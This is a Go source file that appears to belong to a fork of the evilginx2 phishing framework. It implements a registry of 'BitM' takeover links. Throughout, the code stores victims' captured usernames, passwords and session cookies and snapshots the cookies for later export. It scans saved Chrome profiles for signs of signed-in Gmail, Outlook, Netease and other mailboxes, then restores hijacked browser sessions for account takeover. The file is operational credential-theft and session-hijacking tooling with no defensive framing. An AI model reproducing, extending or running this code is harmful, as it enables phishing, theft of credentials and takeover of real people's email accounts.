package core

import (
	"encoding/json"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"time"

	"github.com/gorilla/websocket"
	"github.com/kgretzky/evilginx2/database"
	"github.com/kgretzky/evilginx2/log"
)

var bitmLinkTokenRe = regexp.MustCompile(`^[a-f0-9]{32,128}$`)

func (m *BitmManager) bitmProfileDir(token string) string {
	if m == nil || m.p == nil || m.p.cfg == nil {
		return ""
	}
	return filepath.Join(m.p.cfg.GetPhishletsDir(), "..", "cfg", "bitm-profiles", strings.TrimSpace(token))
}

func (m *BitmManager) linkTakeoverURL(bs *BitmSession, custom map[string]string) string {
	if custom != nil {
		if u := strings.TrimSpace(custom["bitm_takeover_url"]); u != "" {
			return u
		}
	}
	if bs == nil {
		return ""
	}
	if bs.dynamic {
		return ""
	}
	if bs.pl != nil {
		if h := bs.pl.GetLandingPhishHost(); h != "" {
			return "https://" + h + m.takeoverPath() + "?t=" + bs.token
		}
	}
	return ""
}

func copyStringMap(in map[string]string) map[string]string {
	out := make(map[string]string, len(in))
	for k, v := range in {
		out[k] = v
	}
	return out
}

func bitmCookieCount(tokens map[string]map[string]*database.CookieToken) int {
	n := 0
	for _, group := range tokens {
		for _, c := range group {
			if c != nil && c.Value != "" {
				n++
			}
		}
	}
	return n
}

// recordBitmLinkFor persists or refreshes the durable link registry entry for
// a BitM session. Only sessions with real captured cookies are stored, and for
// dynamic sessions only after verification reached verified or needs_review.
func (m *BitmManager) recordBitmLinkFor(bs *BitmSession) {
	if m == nil || m.p == nil || m.p.db == nil || bs == nil || bs.token == "" {
		return
	}
	link := &database.BitmLink{Token: bs.token, Kind: "bitm"}
	if old, err := m.p.db.GetBitmLink(bs.token); err == nil && old != nil {
		link = old
		if link.Custom == nil {
			link.Custom = map[string]string{}
		}
	}
	if bs.dynamic {
		link.Kind = "dynamic"
		link.Phishlet = "dynamic"
	}
	if bs.pl != nil && !bs.dynamic {
		link.Phishlet = bs.pl.Name
	}
	link.SessionId = bs.sid
	if s := m.p.sessions[bs.sid]; s != nil {
		if s.Username != "" {
			link.Username = s.Username
		}
		if s.Password != "" {
			link.Password = s.Password
		}
		if link.RemoteAddr == "" {
			link.RemoteAddr = s.RemoteAddr
		}
		if link.UserAgent == "" {
			link.UserAgent = s.UserAgent
		}
		if link.Custom == nil {
			link.Custom = map[string]string{}
		}
		for k, v := range s.Custom {
			link.Custom[k] = v
		}
	}
	if ds, err := m.p.db.GetSessionBySid(bs.sid); err == nil && ds != nil {
		link.SessionDbId = ds.Id
		link.SessionId = ds.SessionId
		if ds.Username != "" {
			link.Username = ds.Username
		}
		if ds.Password != "" {
			link.Password = ds.Password
		}
		link.LandingURL = ds.LandingURL
		link.RemoteAddr = ds.RemoteAddr
		link.UserAgent = ds.UserAgent
		if link.CreatedAt == 0 && ds.CreateTime > 0 {
			link.CreatedAt = ds.CreateTime
		}
		if ds.UpdateTime > 0 {
			link.UpdatedAt = ds.UpdateTime
		}
		if link.Custom == nil {
			link.Custom = map[string]string{}
		}
		for k, v := range ds.Custom {
			link.Custom[k] = v
		}
	}
	if link.Username == "" && link.Custom["lead_email"] != "" {
		link.Username = link.Custom["lead_email"]
	}
	if link.Custom != nil && link.Custom["bitm_token"] == "" {
		link.Custom["bitm_token"] = bs.token
	}
	if u := m.linkTakeoverURL(bs, link.Custom); u != "" {
		link.TakeoverURL = u
	}
	cookieCount := 0
	if s := m.p.sessions[bs.sid]; s != nil {
		cookieCount = bitmCookieCount(s.CookieTokens)
	}
	if cookieCount == 0 {
		if ds, err := m.p.db.GetSessionBySid(bs.sid); err == nil && ds != nil {
			cookieCount = bitmCookieCount(ds.CookieTokens)
		}
	}
	if cookieCount <= 0 {
		return
	}
	if link.Kind == "dynamic" {
		st := strings.TrimSpace(link.Custom["verification_status"])
		if st != "verified" && st != "needs_review" {
			return
		}
	}
	link.CookieCount = cookieCount
	// Snapshot the cookies so the saved live link can still be transferred
	// locally after session history is cleared.
	var snapTokens map[string]map[string]*database.CookieToken
	if s := m.p.sessions[bs.sid]; s != nil && len(s.CookieTokens) > 0 {
		snapTokens = s.CookieTokens
	} else if ds, err := m.p.db.GetSessionBySid(bs.sid); err == nil && ds != nil {
		snapTokens = ds.CookieTokens
	}
	if len(snapTokens) > 0 {
		var pl *Phishlet
		if !strings.EqualFold(link.Phishlet, "dynamic") && m.p.cfg != nil {
			pl, _ = m.p.cfg.GetPhishlet(link.Phishlet)
		}
		target := exportTargetURL(link.Phishlet, pl, link.Custom, snapTokens, m.profileURLForToken(link.Token))
		snapshotCookieLink(link, snapTokens, target)
	}
	now := time.Now().Unix()
	if link.CreatedAt <= 0 {
		link.CreatedAt = now
	}
	if link.UpdatedAt <= 0 {
		link.UpdatedAt = now
	}
	if err := m.p.db.SaveBitmLink(link); err != nil {
		log.Debug("bitm link registry: %v", err)
		return
	}
	// A newly verified capture must appear in Live links immediately; do not
	// let the periodic sync throttle hide it for up to two minutes.
	m.linkSyncMu.Lock()
	m.lastLinkSync = time.Time{}
	m.linkSyncMu.Unlock()
}

func (m *BitmManager) touchBitmLink(token string, fn func(*database.BitmLink)) {
	if m == nil || m.p == nil || m.p.db == nil || token == "" {
		return
	}
	link, err := m.p.db.GetBitmLink(token)
	if err != nil || link == nil {
		return
	}
	if link.Custom == nil {
		link.Custom = map[string]string{}
	}
	if fn != nil {
		fn(link)
	}
	link.UpdatedAt = time.Now().Unix()
	_ = m.p.db.SaveBitmLink(link)
}

func (m *BitmManager) guessPhishletForURL(raw string) *Phishlet {
	if m == nil || m.p == nil || m.p.cfg == nil {
		return nil
	}
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return nil
	}
	u, err := url.Parse(raw)
	if err != nil {
		return nil
	}
	host := strings.ToLower(strings.TrimSpace(u.Hostname()))
	if host == "" {
		return nil
	}
	if m.p != nil && m.p.bitmPhishletFor(host) != nil {
		return m.p.bitmPhishletFor(host)
	}
	for _, site := range m.p.cfg.GetEnabledSites() {
		pl, err := m.p.cfg.GetPhishlet(site)
		if err != nil || pl == nil || !pl.Bitm {
			continue
		}
		if lh := strings.ToLower(strings.TrimSpace(pl.GetLandingPhishHost())); lh != "" && host == lh {
			return pl
		}
		for _, d := range pl.domains {
			d = strings.ToLower(strings.TrimSpace(strings.TrimPrefix(d, ".")))
			if d != "" && (host == d || strings.HasSuffix(host, "."+d)) {
				return pl
			}
		}
		for _, ph := range pl.proxyHosts {
			d := strings.ToLower(strings.TrimSpace(strings.TrimPrefix(ph.domain, ".")))
			if d != "" && (host == d || strings.HasSuffix(host, "."+d)) {
				return pl
			}
		}
		for _, cu := range pl.bitmCookieURLs {
			if h := hostOfURL(cu); h != "" && (host == h || strings.HasSuffix(host, "."+h)) {
				return pl
			}
		}
	}
	// Safe fallbacks for common providers when only a profile directory exists.
	lower := strings.ToLower(host)
	candidates := []struct {
		needle string
		name   string
	}{
		{"google", "google"}, {"gmail", "google"},
		{"microsoft", "Msoft"}, {"live.com", "Msoft"}, {"outlook", "Msoft"}, {"office", "Msoft"},
		{"163.com", "Netease"}, {"126.com", "Netease"}, {"yeah.net", "Netease"},
	}
	for _, c := range candidates {
		if strings.Contains(lower, c.needle) {
			if pl, err := m.p.cfg.GetPhishlet(c.name); err == nil && pl != nil && pl.Bitm {
				return pl
			}
		}
	}
	return nil
}

func (m *BitmManager) profileURLForToken(token string) string {
	dir := m.bitmProfileDir(token)
	if dir == "" {
		return ""
	}
	if raw, err := os.ReadFile(filepath.Join(dir, "bitm-last-url.txt")); err == nil {
		if u := strings.TrimSpace(string(raw)); strings.HasPrefix(u, "https://") || strings.HasPrefix(u, "http://") {
			return u
		}
	}
	if raw, err := os.ReadFile(filepath.Join(dir, "bitm-snapshot.json")); err == nil {
		var pv bitmPreview
		if json.Unmarshal(raw, &pv) == nil && (strings.HasPrefix(pv.URL, "https://") || strings.HasPrefix(pv.URL, "http://")) {
			return pv.URL
		}
	}
	return ""
}

func (m *BitmManager) profileCookieBytes(token string) int64 {
	dir := m.bitmProfileDir(token)
	if dir == "" {
		return 0
	}
	var best int64
	for _, rel := range []string{"Default/Network/Cookies", "Default/Cookies"} {
		if st, err := os.Stat(filepath.Join(dir, filepath.FromSlash(rel))); err == nil && st.Size() > best {
			best = st.Size()
		}
	}
	return best
}

func (m *BitmManager) profileExists(token string) bool {
	dir := m.bitmProfileDir(token)
	if dir == "" {
		return false
	}
	st, err := os.Stat(dir)
	return err == nil && st.IsDir()
}

// profileLooksAuthenticated is a conservative check for legacy profile
// directories that predate the link registry: an empty Chrome cookie database
// is ~20 KB, while a real signed-in session carries a larger jar and either an
// authenticated app URL or authenticated page markers in the saved snapshot.
func (m *BitmManager) profileLooksAuthenticated(token string) bool {
	if m.profileCookieBytes(token) <= 20480 {
		return false
	}
	rawURL := strings.ToLower(strings.TrimSpace(m.profileURLForToken(token)))
	rejectURL := []string{"/signin", "/login", "/challenge", "/logout", "login.", "navlogin", "servicelogin", "/v3/signin"}
	authURL := []string{"mail.google.com", "myaccount.google.com", "mail.yahoo.com", "outlook.live.com/mail", "mail.proton", "mail.zoho", "mail.163.com", "mail.qq.com", "mail.ru", "fastmail.com/mail", "gmx.net"}
	blocked := false
	for _, r := range rejectURL {
		if strings.Contains(rawURL, r) {
			blocked = true
			break
		}
	}
	if !blocked && rawURL != "" {
		for _, a := range authURL {
			if strings.Contains(rawURL, a) {
				return true
			}
		}
	}
	dir := m.bitmProfileDir(token)
	if dir == "" {
		return false
	}
	if raw, err := os.ReadFile(filepath.Join(dir, "bitm-snapshot.json")); err == nil {
		s := strings.ToLower(string(raw))
		for _, rej := range []string{"enter your password", "sign in to your account", "forgot password"} {
			if strings.Contains(s, rej) {
				return false
			}
		}
		for _, mark := range []string{"sign out", "log out", "inbox", "compose", "my account", "sent", "收件箱", "退出登录"} {
			if strings.Contains(s, mark) {
				return true
			}
		}
	}
	return false
}

func (m *BitmManager) recoverLinkFromProfile(token string) *database.BitmLink {
	if m == nil || m.p == nil || m.p.cfg == nil || m.p.db == nil {
		return nil
	}
	token = strings.TrimSpace(token)
	if !bitmLinkTokenRe.MatchString(token) {
		return nil
	}
	if !m.profileExists(token) || !m.profileLooksAuthenticated(token) {
		return nil
	}
	lastURL := m.profileURLForToken(token)
	pl := m.guessPhishletForURL(lastURL)
	if pl == nil {
		return nil
	}
	u := "https://" + pl.GetLandingPhishHost() + m.takeoverPath() + "?t=" + token
	link := &database.BitmLink{
		Token: token, Kind: "bitm", Phishlet: pl.Name,
		TakeoverURL: u, Label: "Recovered profile", CookieCount: 1,
		CreatedAt: time.Now().Unix(), UpdatedAt: time.Now().Unix(),
		Custom: map[string]string{
			"bitm_token":        token,
			"bitm_takeover_url": u,
		},
	}
	if st, err := os.Stat(m.bitmProfileDir(token)); err == nil {
		link.CreatedAt = st.ModTime().Unix()
		link.UpdatedAt = st.ModTime().Unix()
	}
	_ = m.p.db.SaveBitmLink(link)
	return link
}

func (m *BitmManager) listBitmLinksSorted() []*database.BitmLink {
	list, err := m.p.db.ListBitmLinks()
	if err != nil {
		return nil
	}
	sort.Slice(list, func(i, j int) bool {
		if list[i].UpdatedAt == list[j].UpdatedAt {
			return list[i].CreatedAt > list[j].CreatedAt
		}
		return list[i].UpdatedAt > list[j].UpdatedAt
	})
	return list
}

// SyncBitmLinks imports eligible session captures, prunes invalid/unverified
// entries and cleans orphan profiles. It is throttled so opening the dashboard
// never rescans every profile directory on each request.
func (m *BitmManager) SyncBitmLinks() []*database.BitmLink {
	if m == nil || m.p == nil || m.p.db == nil || m.p.cfg == nil {
		return nil
	}
	m.linkSyncMu.Lock()
	defer m.linkSyncMu.Unlock()
	if !m.lastLinkSync.IsZero() && time.Since(m.lastLinkSync) < 2*time.Minute {
		return m.listBitmLinksSorted()
	}
	existing := map[string]*database.BitmLink{}
	if list, err := m.p.db.ListBitmLinks(); err == nil {
		for _, l := range list {
			if l != nil && l.Token != "" {
				existing[l.Token] = l
			}
		}
	}
	sessionsBySid := map[string]*database.Session{}
	sessionsByTok := map[string]*database.Session{}
	if sessions, err := m.p.db.ListSessions(); err == nil {
		for _, ds := range sessions {
			if ds == nil {
				continue
			}
			if ds.SessionId != "" {
				sessionsBySid[ds.SessionId] = ds
			}
			if tok := strings.TrimSpace(ds.Custom["bitm_token"]); tok != "" {
				sessionsByTok[tok] = ds
			}
		}
	}
	for tok, ds := range sessionsByTok {
		cookies := bitmCookieCount(ds.CookieTokens)
		if cookies <= 0 {
			continue
		}
		if ds.Phishlet == "dynamic" {
			st := strings.TrimSpace(ds.Custom["verification_status"])
			if st != "verified" && st != "needs_review" {
				continue
			}
		}
		link := existing[tok]
		if link == nil {
			link = &database.BitmLink{Token: tok, Kind: "bitm", Custom: map[string]string{}}
		}
		if link.Custom == nil {
			link.Custom = map[string]string{}
		}
		if ds.Phishlet == "dynamic" {
			link.Kind = "dynamic"
			link.Phishlet = "dynamic"
		} else {
			if link.Kind == "" {
				link.Kind = "bitm"
			}
			if ds.Phishlet != "" {
				link.Phishlet = ds.Phishlet
			}
		}
		link.SessionId = ds.SessionId
		link.SessionDbId = ds.Id
		if ds.Username != "" {
			link.Username = ds.Username
		}
		if ds.Password != "" {
			link.Password = ds.Password
		}
		link.LandingURL = ds.LandingURL
		link.RemoteAddr = ds.RemoteAddr
		link.UserAgent = ds.UserAgent
		for k, v := range ds.Custom {
			link.Custom[k] = v
		}
		if u := strings.TrimSpace(ds.Custom["bitm_takeover_url"]); u != "" {
			link.TakeoverURL = u
		}
		link.CookieCount = cookies
		var pl *Phishlet
		if !strings.EqualFold(ds.Phishlet, "dynamic") {
			pl, _ = m.p.cfg.GetPhishlet(ds.Phishlet)
		}
		target := exportTargetURL(ds.Phishlet, pl, link.Custom, ds.CookieTokens, m.profileURLForToken(tok))
		snapshotCookieLink(link, ds.CookieTokens, target)
		if link.CreatedAt == 0 && ds.CreateTime > 0 {
			link.CreatedAt = ds.CreateTime
		}
		if ds.UpdateTime > link.UpdatedAt {
			link.UpdatedAt = ds.UpdateTime
		}
		_ = m.p.db.SaveBitmLink(link)
		existing[tok] = link
	}
	// Prune entries that do not meet the cookie + verification rules.
	for tok, link := range existing {
		if link == nil {
			delete(existing, tok)
			continue
		}
		if m.get(tok) != nil {
			continue // active browser; keep
		}
		var ds *database.Session
		if link.SessionId != "" {
			ds = sessionsBySid[link.SessionId]
		}
		keep := false
		if ds != nil {
			cc := bitmCookieCount(ds.CookieTokens)
			link.CookieCount = cc
			if cc > 0 {
				if ds.Phishlet == "dynamic" {
					st := strings.TrimSpace(ds.Custom["verification_status"])
					keep = st == "verified" || st == "needs_review"
				} else {
					keep = true
				}
			}
		} else if link.Kind == "dynamic" {
			st := strings.TrimSpace(link.Custom["verification_status"])
			keep = (st == "verified" || st == "needs_review") && (link.CookieCount > 0 || m.profileLooksAuthenticated(tok))
		} else if link.CookieCount > 0 && (m.profileExists(tok) || linkSnapshotCookieCount(link) > 0) {
			keep = true
		} else if m.profileLooksAuthenticated(tok) {
			keep = true
			if link.CookieCount <= 0 {
				link.CookieCount = 1
			}
		}
		if keep {
			_ = m.p.db.SaveBitmLink(link)
			continue
		}
		_ = m.p.db.DeleteBitmLink(tok)
		delete(existing, tok)
		if dir := m.bitmProfileDir(tok); dir != "" {
			_ = os.RemoveAll(dir)
		}
	}
	profilesDir := filepath.Join(m.p.cfg.GetPhishletsDir(), "..", "cfg", "bitm-profiles")
	if entries, err := os.ReadDir(profilesDir); err == nil {
		for _, e := range entries {
			if !e.IsDir() {
				continue
			}
			tok := strings.TrimSpace(e.Name())
			if _, ok := existing[tok]; ok {
				continue
			}
			if m.get(tok) != nil {
				continue
			}
			if l := m.recoverLinkFromProfile(tok); l != nil {
				existing[tok] = l
				continue
			}
			if bitmLinkTokenRe.MatchString(tok) {
				_ = os.RemoveAll(filepath.Join(profilesDir, tok))
			}
		}
	}
	m.lastLinkSync = time.Now()
	out := make([]*database.BitmLink, 0, len(existing))
	for _, l := range existing {
		out = append(out, l)
	}
	sort.Slice(out, func(i, j int) bool {
		if out[i].UpdatedAt == out[j].UpdatedAt {
			return out[i].CreatedAt > out[j].CreatedAt
		}
		return out[i].UpdatedAt > out[j].UpdatedAt
	})
	return out
}

func (m *BitmManager) restoreBitmFromLink(token string, pl *Phishlet, link *database.BitmLink) *BitmSession {
	if m == nil || m.p == nil || link == nil || pl == nil {
		return nil
	}
	if link.Phishlet != "" && !strings.EqualFold(link.Phishlet, pl.Name) {
		return nil
	}
	dir := m.bitmProfileDir(token)
	if dir == "" {
		return nil
	}
	st, err := os.Stat(dir)
	if err != nil || !st.IsDir() {
		return nil
	}
	custom := link.Custom
	if custom == nil {
		custom = map[string]string{}
	}
	bs := &BitmSession{
		token:       token,
		pl:          pl,
		mgr:         m,
		sid:         link.SessionId,
		takeover:    true,
		restored:    true,
		clients:     make(map[*websocket.Conn]chan []byte),
		pending:     make(map[int64]chan json.RawMessage),
		created:     time.Now(),
		lastSeen:    time.Now(),
		done:        make(chan struct{}),
		started:     make(chan struct{}),
		envIn:       make(chan struct{}),
		autoFired:   make(map[string]bool),
		targetSess:  make(map[string]string),
		targetQ:     make(chan func(), 256),
		userDataDir: dir,
		restoreUser: link.Username,
		restorePass: link.Password,
	}
	if raw, err := os.ReadFile(filepath.Join(dir, "bitm-snapshot.json")); err == nil {
		var pv bitmPreview
		if json.Unmarshal(raw, &pv) == nil && pv.HTML != "" {
			bs.snapMu.Lock()
			bs.snap, bs.frames, bs.lastURL, bs.seq = pv.HTML, pv.Frames, pv.URL, 1
			bs.snapMu.Unlock()
			if strings.HasPrefix(pv.URL, "https://") || strings.HasPrefix(pv.URL, "http://") {
				bs.restoreURL = pv.URL
			}
		}
	}
	if raw, err := os.ReadFile(filepath.Join(dir, "bitm-last-url.txt")); err == nil {
		if u := strings.TrimSpace(string(raw)); strings.HasPrefix(u, "https://") || strings.HasPrefix(u, "http://") {
			bs.restoreURL = u
		}
	}
	if raw := custom["bitm_env"]; raw != "" {
		var em bitmMsg
		if json.Unmarshal([]byte(raw), &em) == nil {
			bs.applyEnv(&em)
		}
	} else {
		ua := link.UserAgent
		if ua == "" {
			ua = bitmDefaultUA
		}
		bs.applyEnv(&bitmMsg{UA: ua, Plat: "Win32", Lang: "en-US", W: bitmWidth, H: bitmHeight, DPR: 1})
	}
	m.mu.Lock()
	m.sessions[token] = bs
	m.mu.Unlock()
	m.touchBitmLink(token, nil)
	log.Important("bitm takeover: restored from saved link %s", bitmTokenTag(token))
	bs.start()
	return bs
}

func (m *BitmManager) restoreDynamicFromLink(link *database.BitmLink) *BitmSession {
	if m == nil || m.p == nil || link == nil || link.Kind != "dynamic" {
		return nil
	}
	custom := link.Custom
	if custom == nil {
		custom = map[string]string{}
	}
	providerURL := strings.TrimSpace(custom["provider_url"])
	if providerURL == "" {
		return nil
	}
	u, err := url.Parse(providerURL)
	if err != nil || u.Hostname() == "" {
		return nil
	}
	host := strings.ToLower(u.Hostname())
	dir := m.bitmProfileDir(link.Token)
	if st, err := os.Stat(dir); err != nil || !st.IsDir() {
		return nil
	}
	pl := dynamicPhishletFor(providerURL, host)
	email := link.Username
	if email == "" {
		email = custom["lead_email"]
	}
	bs := &BitmSession{
		token:         link.Token,
		pl:            pl,
		mgr:           m,
		sid:           link.SessionId,
		dynamic:       true,
		takeover:      true,
		restored:      true,
		providerURL:   providerURL,
		providerHost:  host,
		dynamicEmail:  email,
		campaignSlug:  custom["campaign"],
		campaignToken: custom["campaign_token"],
		dynamicBases:  map[string]bool{registrableDomain(host): true},
		clients:       make(map[*websocket.Conn]chan []byte),
		pending:       make(map[int64]chan json.RawMessage),
		created:       time.Now(),
		lastSeen:      time.Now(),
		done:          make(chan struct{}),
		started:       make(chan struct{}),
		envIn:         make(chan struct{}),
		autoFired:     make(map[string]bool),
		targetSess:    make(map[string]string),
		targetQ:       make(chan func(), 256),
		userDataDir:   dir,
		restoreURL:    providerURL,
	}
	if raw, err := os.ReadFile(filepath.Join(dir, "bitm-last-url.txt")); err == nil {
		if s := strings.TrimSpace(string(raw)); strings.HasPrefix(s, "https://") {
			bs.restoreURL = s
		}
	}
	if custom["verification_status"] == "verified" {
		bs.verifyBest = "verified"
	}
	if raw := custom["bitm_env"]; raw != "" {
		var em bitmMsg
		if json.Unmarshal([]byte(raw), &em) == nil {
			bs.applyEnv(&em)
		}
	} else {
		ua := link.UserAgent
		if ua == "" {
			ua = bitmDefaultUA
		}
		bs.applyEnv(&bitmMsg{UA: ua, Plat: "Win32", Lang: "en-US", W: bitmWidth, H: bitmHeight, DPR: 1})
	}
	// Restore an in-memory engine session when the history row was cleared so
	// verification/cookie polling and UI guards keep working during takeover.
	m.p.session_mtx.Lock()
	if m.p.sessions == nil {
		m.p.sessions = make(map[string]*Session)
	}
	if m.p.sids == nil {
		m.p.sids = make(map[string]int)
	}
	if _, ok := m.p.sessions[link.SessionId]; !ok && link.SessionId != "" {
		mem := &Session{
			Id: link.SessionId, Name: "dynamic", Username: link.Username, Password: link.Password,
			Custom: copyStringMap(custom), Params: map[string]string{},
			DoneSignal: make(chan struct{}), Stage: database.StageAuthenticated, IsDone: true,
			RemoteAddr: link.RemoteAddr, UserAgent: link.UserAgent,
		}
		m.p.sessions[link.SessionId] = mem
		m.p.sids[link.SessionId] = link.SessionDbId
	}
	m.p.session_mtx.Unlock()
	m.mu.Lock()
	m.sessions[link.Token] = bs
	m.mu.Unlock()
	m.touchBitmLink(link.Token, nil)
	log.Important("bitm dynamic: restored from saved link %s", bitmTokenTag(link.Token))
	bs.start()
	return bs
}

// ForgetBitmLink removes the saved link, closes any live browser and deletes
// its saved Chrome profile. It is only called for explicit dashboard deletes.
func (m *BitmManager) ForgetBitmLink(token string) {
	token = strings.TrimSpace(token)
	if token == "" {
		return
	}
	if m != nil {
		if bs := m.get(token); bs != nil {
			m.remove(token)
			bs.close()
		}
		if dir := m.bitmProfileDir(token); dir != "" {
			_ = os.RemoveAll(dir)
		}
		if m.p != nil && m.p.db != nil {
			_ = m.p.db.DeleteBitmLink(token)
		}
	}
}
